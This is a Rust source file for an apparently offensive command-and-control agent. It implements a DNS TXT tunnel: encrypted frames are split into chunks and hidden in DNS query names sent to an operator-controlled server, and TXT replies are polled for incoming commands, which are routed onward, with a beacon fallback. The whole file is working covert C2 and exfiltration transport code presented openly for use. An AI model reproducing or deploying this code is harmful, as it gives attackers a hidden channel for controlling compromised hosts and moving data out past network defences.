//! DNS TXT tunnel client: pushes frames in query names, polls TXT answers.

use std::sync::Arc;
use std::time::Duration;

use c2_dns::{build_query, parse_response, poll_name, send_name, MAX_CHUNK};
use c2_transport::Reassembler;
use serde_json::Value;
use tokio::net::UdpSocket;
use tokio::sync::mpsc;

use crate::{hello_value, route_incoming, Runtime};

/// Wire identity for this agent: an opaque label plus the per-agent key.
pub struct Options {
    pub label: Option<String>,
    pub key: Option<[u8; 32]>,
    pub suffix: String,
}

impl Options {
    fn label(&self, agent: &str) -> String {
        self.label.clone().unwrap_or_else(|| agent.to_string())
    }

    fn seal(&self, plain: &[u8]) -> Vec<u8> {
        match &self.key {
            Some(key) => c2_protocol::seal::seal(key, plain),
            None => plain.to_vec(),
        }
    }

    fn open(&self, sealed: &[u8]) -> Option<Vec<u8>> {
        match &self.key {
            Some(key) => c2_protocol::seal::open(key, sealed),
            None => Some(sealed.to_vec()),
        }
    }
}

pub(crate) async fn run(rt: Arc<Runtime>, server: String, options: Arc<Options>) {
    let socket = match UdpSocket::bind("0.0.0.0:0").await {
        Ok(socket) => Arc::new(socket),
        Err(error) => {
            tracing::error!(error = %error, "dns bind failed");
            std::process::exit(1);
        }
    };

    let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
    *rt.out.lock().expect("out mutex") = Some(tx);

    {
        let socket = socket.clone();
        let server = server.clone();
        let options = options.clone();
        let hello = hello_value(&rt);
        let agent_id = rt.agent_id.clone();
        tokio::spawn(async move {
            let label = options.label(&agent_id);
            send_frame(&socket, &server, &label, &options, &hello).await;
            while let Some(value) = rx.recv().await {
                send_frame(&socket, &server, &label, &options, &value).await;
            }
        });
    }

    rt.connected
        .store(true, std::sync::atomic::Ordering::SeqCst);
    let mut reassembler = Reassembler::new();
    let mut misses: u32 = 0;
    let label = options.label(&rt.agent_id);
    loop {
        let name = poll_name(&label, &options.suffix);
        let query_id = rand::random::<u16>();
        let packet = build_query(query_id, &name);
        if let Err(error) = socket.send_to(&packet, server.as_str()).await {
            tracing::debug!(server = %server, error = %error, "dns poll send failed");
        }

        let mut buffer = [0u8; 4096];
        let deadline = std::time::Instant::now() + Duration::from_millis(700);
        loop {
            let remaining = deadline.saturating_duration_since(std::time::Instant::now());
            if remaining.is_zero() {
                break;
            }
            let Ok(Ok((size, _))) =
                tokio::time::timeout(remaining, socket.recv_from(&mut buffer)).await
            else {
                break;
            };
            let Some((reply_id, texts)) = parse_response(&buffer[..size]) else {
                continue;
            };
            if reply_id != query_id {
                // Acknowledgement of an earlier send; drain and keep looking.
                continue;
            }
            misses = 0;
            rt.connected
                .store(true, std::sync::atomic::Ordering::SeqCst);
            for text in texts {
                match reassembler.accept_bytes(&text) {
                    Ok(Some(frame)) => {
                        let Some(plain) = options.open(&frame) else {
                            tracing::debug!("dns frame failed to open");
                            continue;
                        };
                        if let Ok(value) = serde_json::from_slice::<Value>(&plain) {
                            route_incoming(&rt, &value);
                        }
                    }
                    Ok(None) => {}
                    Err(_) => reassembler = Reassembler::new(),
                }
            }
            break;
        }

        // No answer at all for a while means the channel is gone; the
        // beacon takes over until it comes back.
        if misses == 0 {
            misses = 1;
        } else {
            misses += 1;
        }
        if misses > 8 {
            rt.connected
                .store(false, std::sync::atomic::Ordering::SeqCst);
        }
        tokio::time::sleep(Duration::from_millis(250)).await;
    }
}

async fn send_frame(
    socket: &UdpSocket,
    server: &str,
    label: &str,
    options: &Options,
    value: &Value,
) {
    let payload = value.to_string();
    let frame_id = format!("{:08x}", rand::random::<u32>());
    let sealed = options.seal(payload.as_bytes());
    let bytes = sealed.as_slice();

    if bytes.is_empty() {
        let name = send_name(&frame_id, 0, 1, b"", label, &options.suffix);
        let packet = build_query(rand::random::<u16>(), &name);
        let _ = socket.send_to(&packet, server).await;
        return;
    }

    let total = bytes.len().div_ceil(MAX_CHUNK);
    for (seq, chunk) in bytes.chunks(MAX_CHUNK).enumerate() {
        let name = send_name(&frame_id, seq, total, chunk, label, &options.suffix);
        let packet = build_query(rand::random::<u16>(), &name);
        // UDP: duplicate once; the server ignores repeats.
        let _ = socket.send_to(&packet, server).await;
        let _ = socket.send_to(&packet, server).await;
        // Windows timer granularity makes a 2 ms sleep last ~15 ms, so pause
        // once per burst instead of once per packet.
        if (seq + 1) % 16 == 0 {
            tokio::time::sleep(Duration::from_millis(2)).await;
        }
    }
}
